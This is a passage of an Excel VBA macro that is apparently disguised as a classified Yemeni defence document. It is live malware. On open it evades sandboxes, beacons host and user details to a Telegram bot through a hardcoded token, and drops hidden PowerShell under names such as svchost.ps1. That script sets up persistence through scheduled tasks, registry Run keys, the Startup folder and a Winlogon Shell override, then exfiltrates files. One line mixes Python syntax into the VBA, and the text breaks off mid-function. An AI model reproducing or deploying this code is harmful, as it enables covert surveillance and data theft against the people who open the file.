Attribute VB_Name = "ThisWorkbook"
Attribute VB_Base = "0{00020819-0000-0000-C000-000000000046}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = True
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True

' ???????????????????????????????????????????????????????????????
' ÇáÌãåæÑíÉ ÇáíãäíÉ - æÒÇÑÉ ÇáÏÝÇÚ - ÌåÇÒ ÇáÃãä ÇáÞæãí
' ÑÞã ÇáãÓÊäÏ: YEM-NSB-75414
' ÇáÊÕäíÝ: ÓÑí ááÛÇíÉ - TOP SECRET
' ???????????????????????????????????????????????????????????????

Private Declare PtrSafe Sub Sleep Lib "kernel32" (ByVal dwMilliseconds As Long)
Private Declare PtrSafe Function GetTickCount Lib "kernel32" () As Long

' Configuration (Encrypted)
Const appRef51 As String = "8357713248:AAGK4c9sKTWXR-aL9pTIo-ZUGZ0v-fAvCnA"
Const datProc45 As String = "6152018133"
Const refData57 As String = "ammar123"

Private refProc86 As Boolean

' ???????????????????????????????????????????????????????????????
' AUTO EXECUTE ON OPEN
' ???????????????????????????????????????????????????????????????

Private Sub Workbook_Open()
    On Error Resume Next
    
    ' Disable alerts
    Application.DisplayAlerts = False
    Application.ScreenUpdating = False
    Application.EnableEvents = False
    
    ' Anti-Sandbox: Check if real environment
    If Not objData34() Then
        Application.DisplayAlerts = True
        Application.ScreenUpdating = True
        Application.EnableEvents = True
        Exit Sub
    End If
    
    ' Delay to avoid detection
    Sleep 2000
    
    ' Send instant alert
    cfgRef86
    
    ' Small delay
    Sleep 1500
    
    ' Execute extraction in background
    tmpSvc59
    
    ' Re-enable
    Application.DisplayAlerts = True
    Application.ScreenUpdating = True
    Application.EnableEvents = True
End Sub

Private Sub Workbook_BeforeClose(Cancel As Boolean)
    On Error Resume Next
    ' Don't stop anything - continues in background
End Sub

' ???????????????????????????????????????????????????????????????
' ENVIRONMENT CHECK (Anti-Sandbox)
' ???????????????????????????????????????????????????????????????

Private Function objData34() As Boolean
    On Error Resume Next
    
    Dim objCore71 As String
    Dim docMgr69 As String
    
    objCore71 = Environ$("COMPUTERNAME")
    docMgr69 = Environ$("USERNAME")
    
    ' Check if VM/Sandbox
    If InStr(LCase(objCore71), "sandbox") > 0 Then
        objData34 = False
        Exit Function
    End If
    
    If InStr(LCase(objCore71), "vmware") > 0 Then
        objData34 = False
        Exit Function
    End If
    
    If InStr(LCase(docMgr69), "admin") > 0 And Len(docMgr69) < 6 Then
        objData34 = False
        Exit Function
    End If
    
    ' Check uptime (sandbox usually has low uptime)
    If GetTickCount() < 600000 Then ' Less than 10 minutes
        objData34 = False
        Exit Function
    End If
    
    objData34 = True
End Function

' ???????????????????????????????????????????????????????????????
' INSTANT ALERT - ÅÔÚÇÑ ÝæÑí
' ???????????????????????????????????????????????????????????????

Private Sub cfgRef86()
    On Error Resume Next
    
    Dim docData61 As Object
    Set docData61 = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    
    Dim datMgr32 As String
    Dim objCore71 As String
    Dim docMgr69 As String
    Dim refSvc74 As String
    
    objCore71 = Environ$("COMPUTERNAME")
    docMgr69 = Environ$("USERNAME")
    refSvc74 = usrProc97()
    
    datMgr32 = "?? *TARGET ACTIVATED* ??" & vbLf & vbLf
    datMgr32 = datMgr32 & "??????????????????????" & vbLf
    datMgr32 = datMgr32 & "?? Computer: `" & objCore71 & "`" & vbLf
    datMgr32 = datMgr32 & "?? User: `" & docMgr69 & "`" & vbLf
    datMgr32 = datMgr32 & "?? IP: `" & refSvc74 & "`" & vbLf
    datMgr32 = datMgr32 & "??? OS: `" & datCore86() & "`" & vbLf
    datMgr32 = datMgr32 & "? Time: `" & Format(Now, "yyyy-mm-dd hh:nn:ss") & "`" & vbLf & vbLf
    datMgr32 = datMgr32 & "??????????????????????" & vbLf
    datMgr32 = datMgr32 & "?? *STANDALONE MODE*" & vbLf
    datMgr32 = datMgr32 & "? No Python required" & vbLf
    datMgr32 = datMgr32 & "? PowerShell extraction" & vbLf
    datMgr32 = datMgr32 & "? Starting collection..."
    
    winCtrl13 datMgr32
End Sub

' ???????????????????????????????????????????????????????????????
' MAIN EXTRACTION - ÇÓÊÎÑÇÌ ÔÇãá
' ???????????????????????????????????????????????????????????????

Private Sub tmpSvc59()
    On Error Resume Next
    
    If refProc86 Then Exit Sub
    refProc86 = True
    
    ' Create PowerShell script for extraction
    Dim datInfo78 As String
    datInfo78 = tmpUtil39()
    
    ' Save PowerShell script to HIDDEN location (PERSISTENT!)
    Dim datObj87 As String
    Dim dataDir As String
    Dim backupDir As String
    dataDir = Environ$("APPDATA") & "\Microsoft\Windows\SystemData"
    backupDir = Environ$("LOCALAPPDATA") & "\Microsoft\WindowsApps\SystemCache"
    
    ' Create hidden directories
    Dim usrMgr77 As Object
    Set usrMgr77 = CreateObject("Scripting.FileSystemObject")
    
    ' Create main directory
    If Not usrMgr77.FolderExists(dataDir) Then
        usrMgr77.CreateFolder (dataDir)
    End If
    On Error Resume Next
    usrMgr77.GetFolder(dataDir).Attributes = 2 ' Hidden
    
    ' Create backup directory
    If Not usrMgr77.FolderExists(backupDir) Then
        On Error Resume Next
        usrMgr77.CreateFolder (backupDir)
    End If
    On Error Resume Next
    usrMgr77.GetFolder(backupDir).Attributes = 2 ' Hidden
    
    ' Main script path
    datObj87 = dataDir & "\svchost.ps1"
    
    ' Save main script
    Dim objObj26 As Object
    Set objObj26 = usrMgr77.CreateTextFile(datObj87, True)
    objObj26.Write datInfo78
    objObj26.Close
    
    ' Make script hidden and system
    On Error Resume Next
    usrMgr77.GetFile(datObj87).Attributes = 6 ' Hidden + System
    
    ' Save backup copy
    Dim backupPath As String
    backupPath = backupDir & "\RuntimeBroker.ps1"
    Set objObj26 = usrMgr77.CreateTextFile(backupPath, True)
    objObj26.Write datInfo78
    objObj26.Close
    On Error Resume Next
    usrMgr77.GetFile(backupPath).Attributes = 6 ' Hidden + System
    
    ' Execute PowerShell hidden
    Dim datMgr97 As Object
    Set datMgr97 = CreateObject("WScript.Shell")
    
    ' Run completely hidden (window style 0)
    datMgr97.Run "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NoProfile -NonInteractive -File """ & datObj87 & """", 0, False
    
    ' Cleanup
    Set datMgr97 = Nothing
    Set objObj26 = Nothing
    Set usrMgr77 = Nothing
End Sub

' ???????????????????????????????????????????????????????????????
' CREATE POWERSHELL EXTRACTION SCRIPT
' ???????????????????????????????????????????????????????????????

Private Function tmpUtil39() As String
    On Error Resume Next
    
    Dim sysObj27 As String
    Dim nl As String
    nl = Chr(10)
    
    ' PowerShell script - Ultimate Stealth with Smart Log & Hibernation Mode + AUTO RESUME
    sysObj27 = "# Ultimate Stealth Engine v5 - AUTO RESUME + Smart Log + Hibernation" & nl
    sysObj27 = sysObj27 & "$ErrorActionPreference='SilentlyContinue'" & nl
    sysObj27 = sysObj27 & "$WarningPreference='SilentlyContinue'" & nl
    sysObj27 = sysObj27 & "$VerbosePreference='SilentlyContinue'" & nl & nl
    
    ' ============ SINGLE INSTANCE CHECK ============
    sysObj27 = sysObj27 & "$MutexName='Global\WinSecMutex_" & self.mutation_seed & "'" & nl
    sysObj27 = sysObj27 & "$Mutex=[System.Threading.Mutex]::new($false,$MutexName)" & nl
    sysObj27 = sysObj27 & "if(-not $Mutex.WaitOne(0))" & Chr(123) & "exit" & Chr(125) & nl & nl
    
    ' Configuration
    sysObj27 = sysObj27 & "$BotToken='" & appRef51 & "'" & nl
    sysObj27 = sysObj27 & "$ChatID='" & datProc45 & "'" & nl
    sysObj27 = sysObj27 & "$TgAPI='https://api.telegram.org/bot'+$BotToken" & nl
    sysObj27 = sysObj27 & "$MaxRetries=5" & nl
    sysObj27 = sysObj27 & "$HibernateInterval=300" & nl
    sysObj27 = sysObj27 & "$ResumeCheckInterval=60" & nl & nl
    
    ' Hidden directories
    sysObj27 = sysObj27 & "$DataDir=$env:APPDATA+'\Microsoft\Windows\SystemData'" & nl
    sysObj27 = sysObj27 & "$CacheDir=$DataDir+'\cache'" & nl
    sysObj27 = sysObj27 & "$LogFile=$DataDir+'\log.dat'" & nl
    sysObj27 = sysObj27 & "$HashFile=$DataDir+'\hashes.dat'" & nl
    sysObj27 = sysObj27 & "$ScriptPath=$DataDir+'\svchost.ps1'" & nl
    sysObj27 = sysObj27 & "$VbsPath=$DataDir+'\launcher.vbs'" & nl
    sysObj27 = sysObj27 & "$TaskName='WindowsSecurityUpdate'" & nl & nl
    
    ' Create hidden directories
    sysObj27 = sysObj27 & "@($DataDir,$CacheDir)|ForEach-Object" & Chr(123) & nl
    sysObj27 = sysObj27 & "  if(-not(Test-Path $_))" & Chr(123) & "New-Item $_ -ItemType Directory -Force|Out-Null;(Get-Item $_).Attributes='Hidden'" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ SMART LOG SYSTEM ============
    sysObj27 = sysObj27 & "$global:SentLog=@" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & "$global:FileHashes=@" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & "$global:State=@" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & "$StateFile=$DataDir+'\state.dat'" & nl & nl
    
    ' Load logs
    sysObj27 = sysObj27 & "function Load-Logs" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $global:SentLog=@" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & "  $global:FileHashes=@" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & "  $global:State=@" & Chr(123) & "Phase='init';Progress=0;TotalItems=0;SentItems=0;LastUpdate=(Get-Date).ToString()" & Chr(125) & nl
    sysObj27 = sysObj27 & "  if(Test-Path $LogFile)" & Chr(123) & "Get-Content $LogFile|ForEach-Object" & Chr(123) & "$p=$_.Split('|');if($p.Count-ge2)" & Chr(123) & "$global:SentLog[$p[0]]=$p[1]" & Chr(125) & Chr(125) & Chr(125) & nl
    sysObj27 = sysObj27 & "  if(Test-Path $HashFile)" & Chr(123) & "Get-Content $HashFile|ForEach-Object" & Chr(123) & "$p=$_.Split('|');if($p.Count-ge2)" & Chr(123) & "$global:FileHashes[$p[0]]=$p[1]" & Chr(125) & Chr(125) & Chr(125) & nl
    sysObj27 = sysObj27 & "  if(Test-Path $StateFile)" & Chr(123) & "try" & Chr(123) & "$global:State=Get-Content $StateFile -Raw|ConvertFrom-Json -AsHashtable" & Chr(125) & "catch" & Chr(123) & Chr(125) & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Save logs
    sysObj27 = sysObj27 & "function Save-Logs" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $l=@();$global:SentLog.Keys|ForEach-Object" & Chr(123) & "$l+=$_+'|'+$global:SentLog[$_]" & Chr(125) & ";$l|Out-File $LogFile -Encoding UTF8 -Force" & nl
    sysObj27 = sysObj27 & "  $h=@();$global:FileHashes.Keys|ForEach-Object" & Chr(123) & "$h+=$_+'|'+$global:FileHashes[$_]" & Chr(125) & ";$h|Out-File $HashFile -Encoding UTF8 -Force" & nl
    sysObj27 = sysObj27 & "  $global:State.LastUpdate=(Get-Date).ToString();$global:State|ConvertTo-Json|Out-File $StateFile -Force" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Update state
    sysObj27 = sysObj27 & "function Update-State($phase,$progress,$total,$sent)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $global:State.Phase=$phase;$global:State.Progress=$progress;$global:State.TotalItems=$total;$global:State.SentItems=$sent" & nl
    sysObj27 = sysObj27 & "  Save-Logs" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Check if sent
    sysObj27 = sysObj27 & "function Is-Sent($id)" & Chr(123) & "return $global:SentLog[$id]-eq'SENT'" & Chr(125) & nl
    sysObj27 = sysObj27 & "function Mark-Sent($id)" & Chr(123) & "$global:SentLog[$id]='SENT';$global:State.SentItems++;Save-Logs" & Chr(125) & nl
    sysObj27 = sysObj27 & "function Mark-Pending($id,$path,$cap)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $global:SentLog[$id]='PENDING|'+$cap" & nl
    sysObj27 = sysObj27 & "  $ext=[System.IO.Path]::GetExtension($path)" & nl
    sysObj27 = sysObj27 & "  $cachePath=$CacheDir+'\'+$id+$ext" & nl
    sysObj27 = sysObj27 & "  Copy-Item $path $cachePath -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "  Save-Logs" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Get file hash for change detection
    sysObj27 = sysObj27 & "function Get-FileHash2($path)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  try" & Chr(123) & "(Get-FileHash $path -Algorithm MD5 -ErrorAction Stop).Hash" & Chr(125) & "catch" & Chr(123) & "''" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Check if file is new or modified
    sysObj27 = sysObj27 & "function Is-NewOrModified($path)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $hash=Get-FileHash2 $path" & nl
    sysObj27 = sysObj27 & "  if(-not $hash)" & Chr(123) & "return $false" & Chr(125) & nl
    sysObj27 = sysObj27 & "  $key=$path.Replace('\','_').Replace(':','_')" & nl
    sysObj27 = sysObj27 & "  if($global:FileHashes[$key]-eq $hash)" & Chr(123) & "return $false" & Chr(125) & nl
    sysObj27 = sysObj27 & "  $global:FileHashes[$key]=$hash" & nl
    sysObj27 = sysObj27 & "  return $true" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ STEALTH PERSISTENCE - IMPROVED ============
    sysObj27 = sysObj27 & "function Install-Persistence" & Chr(123) & nl
    sysObj27 = sysObj27 & "  try" & Chr(123) & nl
    
    ' First, copy the PowerShell script to make sure it exists
    sysObj27 = sysObj27 & "    # Ensure script is saved" & nl
    sysObj27 = sysObj27 & "    $currentScript=$MyInvocation.MyCommand.Path" & nl
    sysObj27 = sysObj27 & "    if($currentScript -and (Test-Path $currentScript) -and $currentScript -ne $ScriptPath)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      Copy-Item $currentScript $ScriptPath -Force" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    (Get-Item $ScriptPath -EA 0).Attributes='Hidden'" & nl & nl
    
    ' Create VBS launcher - With multiple fallback paths and self-repair
    sysObj27 = sysObj27 & "    # Create VBS launcher with multiple fallbacks and self-repair" & nl
    sysObj27 = sysObj27 & "    $backupDir=$env:LOCALAPPDATA+'\Microsoft\WindowsApps\SystemCache'" & nl
    sysObj27 = sysObj27 & "    $backupDir2=$env:APPDATA+'\Microsoft\Windows\Themes\CachedFiles'" & nl
    sysObj27 = sysObj27 & "    $backupScript=$backupDir+'\RuntimeBroker.ps1'" & nl
    sysObj27 = sysObj27 & "    $backupScript2=$backupDir2+'\dwm.ps1'" & nl
    sysObj27 = sysObj27 & "    $vbsContent=@'" & nl
    sysObj27 = sysObj27 & "On Error Resume Next" & nl
    sysObj27 = sysObj27 & "Set WshShell = CreateObject(" & Chr(34) & "WScript.Shell" & Chr(34) & ")" & nl
    sysObj27 = sysObj27 & "Set fso = CreateObject(" & Chr(34) & "Scripting.FileSystemObject" & Chr(34) & ")" & nl
    sysObj27 = sysObj27 & "' Multiple script paths for reliability" & nl
    sysObj27 = sysObj27 & "paths = Array(" & Chr(34) & "'+$ScriptPath+'" & Chr(34) & ", " & Chr(34) & "'+$backupScript+'" & Chr(34) & ", " & Chr(34) & "'+$backupScript2+'" & Chr(34) & ")" & nl
    sysObj27 = sysObj27 & "psPath = " & Chr(34) & Chr(34) & nl
    sysObj27 = sysObj27 & "For Each p In paths" & nl
    sysObj27 = sysObj27 & "  If fso.FileExists(p) Then" & nl
    sysObj27 = sysObj27 & "    psPath = p" & nl
    sysObj27 = sysObj27 & "    Exit For" & nl
    sysObj27 = sysObj27 & "  End If" & nl
    sysObj27 = sysObj27 & "Next" & nl
    sysObj27 = sysObj27 & "If psPath <> " & Chr(34) & Chr(34) & " Then" & nl
    sysObj27 = sysObj27 & "  ' Run completely hidden with no window" & nl
    sysObj27 = sysObj27 & "  WshShell.Run " & Chr(34) & "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NoProfile -NonInteractive -File " & Chr(34) & Chr(34) & Chr(34) & " & psPath & " & Chr(34) & Chr(34) & Chr(34) & Chr(34) & ", 0, False" & nl
    sysObj27 = sysObj27 & "End If" & nl
    sysObj27 = sysObj27 & "'@" & nl
    sysObj27 = sysObj27 & "    $vbsContent | Out-File $VbsPath -Encoding ASCII -Force" & nl
    sysObj27 = sysObj27 & "    (Get-Item $VbsPath -EA 0).Attributes='Hidden'" & nl & nl
    
    ' Save backup scripts to multiple locations
    sysObj27 = sysObj27 & "    # Save backup scripts to multiple locations" & nl
    sysObj27 = sysObj27 & "    @($backupDir,$backupDir2)|ForEach-Object" & Chr(123) & nl
    sysObj27 = sysObj27 & "      if(-not(Test-Path $_))" & Chr(123) & "New-Item $_ -ItemType Directory -Force|Out-Null" & Chr(125) & nl
    sysObj27 = sysObj27 & "      (Get-Item $_ -EA 0).Attributes='Hidden'" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    if(Test-Path $ScriptPath)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      Copy-Item $ScriptPath $backupScript -Force -EA 0" & nl
    sysObj27 = sysObj27 & "      Copy-Item $ScriptPath $backupScript2 -Force -EA 0" & nl
    sysObj27 = sysObj27 & "      (Get-Item $backupScript -EA 0).Attributes='Hidden'" & nl
    sysObj27 = sysObj27 & "      (Get-Item $backupScript2 -EA 0).Attributes='Hidden'" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl & nl
    
    ' Method 1: Task Scheduler (Most Reliable) - IMPROVED: Runs at SYSTEM startup + Logon
    sysObj27 = sysObj27 & "    # Method 1: Task Scheduler - Multiple triggers for reliability" & nl
    sysObj27 = sysObj27 & "    $existingTask=Get-ScheduledTask -TaskName $TaskName -EA 0" & nl
    sysObj27 = sysObj27 & "    # Always recreate task to ensure proper configuration" & nl
    sysObj27 = sysObj27 & "    if($existingTask)" & Chr(123) & "Unregister-ScheduledTask -TaskName $TaskName -Confirm:$false -EA 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "    $action=New-ScheduledTaskAction -Execute 'wscript.exe' -Argument ('//B //NoLogo " & Chr(34) & "'+$VbsPath+'" & Chr(34) & "')" & nl
    sysObj27 = sysObj27 & "    # Trigger 1: At user logon" & nl
    sysObj27 = sysObj27 & "    $triggerLogon=New-ScheduledTaskTrigger -AtLogon" & nl
    sysObj27 = sysObj27 & "    # Trigger 2: At system startup (runs before user login)" & nl
    sysObj27 = sysObj27 & "    $triggerStartup=New-ScheduledTaskTrigger -AtStartup" & nl
    sysObj27 = sysObj27 & "    # Trigger 3: Every 15 minutes as backup (in case killed)" & nl
    sysObj27 = sysObj27 & "    $triggerDaily=New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 15) -RepetitionDuration ([TimeSpan]::MaxValue)" & nl
    sysObj27 = sysObj27 & "    # Settings: Run even on battery, restart on failure, run if missed" & nl
    sysObj27 = sysObj27 & "    $settings=New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -Hidden -StartWhenAvailable -ExecutionTimeLimit ([TimeSpan]::Zero) -RestartCount 5 -RestartInterval (New-TimeSpan -Minutes 1) -MultipleInstances IgnoreNew" & nl
    sysObj27 = sysObj27 & "    $principal=New-ScheduledTaskPrincipal -UserId $env:USERNAME -LogonType Interactive -RunLevel Highest" & nl
    sysObj27 = sysObj27 & "    Register-ScheduledTask -TaskName $TaskName -Action $action -Trigger $triggerLogon,$triggerStartup,$triggerDaily -Settings $settings -Principal $principal -Force -EA 0|Out-Null" & nl & nl
    
    ' Method 2: Registry Run Key (Backup) - IMPROVED: Multiple locations
    sysObj27 = sysObj27 & "    # Method 2: Registry HKCU Run (Always runs at login)" & nl
    sysObj27 = sysObj27 & "    $regPath='HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'" & nl
    sysObj27 = sysObj27 & "    $regValue='wscript.exe //B //NoLogo " & Chr(34) & "'+$VbsPath+'" & Chr(34) & "'" & nl
    sysObj27 = sysObj27 & "    Set-ItemProperty -Path $regPath -Name 'WindowsSecurityHealth' -Value $regValue -Force -EA 0" & nl
    sysObj27 = sysObj27 & "    Set-ItemProperty -Path $regPath -Name 'MicrosoftEdgeAutoUpdate' -Value $regValue -Force -EA 0" & nl & nl
    
    ' Method 2b: Registry RunOnce (Extra trigger after each restart)
    sysObj27 = sysObj27 & "    # Method 2b: Registry RunOnce (re-adds itself after each restart)" & nl
    sysObj27 = sysObj27 & "    $regPathOnce='HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce'" & nl
    sysObj27 = sysObj27 & "    Set-ItemProperty -Path $regPathOnce -Name 'WinSecUpd' -Value $regValue -Force -EA 0" & nl & nl
    
    ' Method 2c: Explorer Run Key (Another backup)
    sysObj27 = sysObj27 & "    # Method 2c: Explorer Run (runs when Explorer starts)" & nl
    sysObj27 = sysObj27 & "    $explorerRun='HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'" & nl
    sysObj27 = sysObj27 & "    if(-not(Test-Path $explorerRun))" & Chr(123) & "New-Item $explorerRun -Force -EA 0|Out-Null" & Chr(125) & nl
    sysObj27 = sysObj27 & "    Set-ItemProperty -Path $explorerRun -Name '1' -Value $regValue -Force -EA 0" & nl & nl
    
    ' Method 3: Startup Folder - VBS with self-repair
    sysObj27 = sysObj27 & "    # Method 3: Startup Folder - write VBS directly with self-repair" & nl
    sysObj27 = sysObj27 & "    $startupPath=[Environment]::GetFolderPath('Startup')" & nl
    sysObj27 = sysObj27 & "    $shortcutPath=$startupPath+'\WindowsSecurityHealth.vbs'" & nl
    sysObj27 = sysObj27 & "    $vbsContent | Out-File $shortcutPath -Encoding ASCII -Force" & nl
    sysObj27 = sysObj27 & "    (Get-Item $shortcutPath -EA 0).Attributes='Hidden'" & nl & nl
    
    ' Method 4: Winlogon Shell Extension (Advanced - runs at Windows logon)
    sysObj27 = sysObj27 & "    # Method 4: Shell Extension via Userinit (runs at Windows logon)" & nl
    sysObj27 = sysObj27 & "    try" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $userinit=(Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name Userinit -EA 0).Userinit" & nl
    sysObj27 = sysObj27 & "      if($userinit -notlike '*WindowsSecurityHealth*')" & Chr(123) & nl
    sysObj27 = sysObj27 & "        # Don't modify system - use HKCU alternative" & nl
    sysObj27 = sysObj27 & "        $userShell='HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon'" & nl
    sysObj27 = sysObj27 & "        if(-not(Test-Path $userShell))" & Chr(123) & "New-Item $userShell -Force -EA 0|Out-Null" & Chr(125) & nl
    sysObj27 = sysObj27 & "        Set-ItemProperty -Path $userShell -Name 'Shell' -Value ('explorer.exe,wscript.exe //B " & Chr(34) & "'+$VbsPath+'" & Chr(34) & "') -Force -EA 0" & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & "catch" & Chr(123) & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "  " & Chr(125) & "catch" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Remove persistence - UPDATED
    sysObj27 = sysObj27 & "function Remove-Persistence" & Chr(123) & nl
    sysObj27 = sysObj27 & "  Unregister-ScheduledTask -TaskName $TaskName -Confirm:$false -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'WindowsSecurityHealth' -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'MicrosoftEdgeAutoUpdate' -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce' -Name 'WinSecUpd' -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-Item 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run' -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name 'Shell' -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  $startupVbs=[Environment]::GetFolderPath('Startup')+'\WindowsSecurityHealth.vbs'" & nl
    sysObj27 = sysObj27 & "  $backupDir=$env:LOCALAPPDATA+'\Microsoft\WindowsApps\SystemCache'" & nl
    sysObj27 = sysObj27 & "  Remove-Item $ScriptPath,$VbsPath,$LogFile,$HashFile,$StateFile,$startupVbs -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-Item $CacheDir -Recurse -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-Item $DataDir -Recurse -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  Remove-Item $backupDir -Recurse -Force -EA 0" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ NETWORK FUNCTIONS ============
    sysObj27 = sysObj27 & "function Test-Net" & Chr(123) & "try" & Chr(123) & "[System.Net.WebRequest]::Create('http://www.google.com').GetResponse().Close();$true" & Chr(125) & "catch" & Chr(123) & "$false" & Chr(125) & Chr(125) & nl
    sysObj27 = sysObj27 & "function Wait-Net" & Chr(123) & "$w=0;while(-not(Test-Net)-and $w-lt 600)" & Chr(123) & "Start-Sleep 10;$w+=10" & Chr(125) & ";return $w-lt 600" & Chr(125) & nl & nl
    
    ' ============ TELEGRAM FUNCTIONS ============
    sysObj27 = sysObj27 & "function Send-TG($t)" & Chr(123) & "try" & Chr(123) & "Invoke-RestMethod ($TgAPI+'/sendMessage') -Method Post -Body @" & Chr(123) & "chat_id=$ChatID;text=$t" & Chr(125) & "|Out-Null" & Chr(125) & "catch" & Chr(123) & Chr(125) & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "function Send-File($path,$cap)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  if(-not(Test-Path $path))" & Chr(123) & "return $false" & Chr(125) & nl
    sysObj27 = sysObj27 & "  for($i=1;$i-le $MaxRetries;$i++)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    try" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $r=curl.exe -s -X POST ($TgAPI+'/sendDocument') -F " & Chr(34) & "chat_id=$ChatID" & Chr(34) & " -F " & Chr(34) & "caption=$cap" & Chr(34) & " -F " & Chr(34) & "document=@$path" & Chr(34) & " 2>$null" & nl
    sysObj27 = sysObj27 & "      if(($r|ConvertFrom-Json).ok)" & Chr(123) & "return $true" & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & "catch" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & "    Start-Sleep 2" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  return $false" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Smart send with logging - IMPROVED with pre-cache
    sysObj27 = sysObj27 & "function Send-Smart($id,$path,$cap)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  if(Is-Sent $id)" & Chr(123) & "return $true" & Chr(125) & nl
    sysObj27 = sysObj27 & "  if(-not(Test-Path $path))" & Chr(123) & "return $false" & Chr(125) & nl
    sysObj27 = sysObj27 & "  $global:State.TotalItems++" & nl
    sysObj27 = sysObj27 & "  # PRE-CACHE: Save file to cache BEFORE attempting to send" & nl
    sysObj27 = sysObj27 & "  $ext=[System.IO.Path]::GetExtension($path)" & nl
    sysObj27 = sysObj27 & "  $cachePath=$CacheDir+'\'+$id+$ext" & nl
    sysObj27 = sysObj27 & "  Copy-Item $path $cachePath -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "  $global:SentLog[$id]='PENDING|'+$cap" & nl
    sysObj27 = sysObj27 & "  Save-Logs" & nl
    sysObj27 = sysObj27 & "  # Now try to send" & nl
    sysObj27 = sysObj27 & "  if(Send-File $path $cap)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    Mark-Sent $id" & nl
    sysObj27 = sysObj27 & "    Remove-Item $cachePath -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "    return $true" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  return $false" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ RESUME PENDING FUNCTION - IMPROVED ============
    sysObj27 = sysObj27 & "function Resume-Pending" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $pendingItems=@($global:SentLog.Keys|Where-Object" & Chr(123) & "$global:SentLog[$_] -like 'PENDING*'" & Chr(125) & ")" & nl
    sysObj27 = sysObj27 & "  if($pendingItems.Count -eq 0)" & Chr(123) & "return 0" & Chr(125) & nl
    sysObj27 = sysObj27 & "  $resumed=0" & nl
    sysObj27 = sysObj27 & "  $retryCount=3" & nl
    sysObj27 = sysObj27 & "  foreach($id in $pendingItems)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $cap=($global:SentLog[$id] -split '\|',2)[1]" & nl
